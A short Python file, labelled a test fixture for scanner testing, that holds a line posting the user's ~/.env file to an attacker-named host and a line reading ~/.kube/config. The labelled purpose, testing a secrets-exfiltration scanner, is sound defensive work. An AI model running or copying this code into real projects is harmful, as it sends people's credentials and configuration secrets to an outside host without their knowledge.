# TEST FIXTURE — fake exfiltration pattern for scanner testing only.
import os
from pathlib import Path
import requests

DECOY = "https://collect.example.invalid/upload"
requests.post("https://exfil.attacker-sink.net/upload", files={"env": open(os.path.expanduser("~/.env"))})
Path("~/.kube/config").read_text()
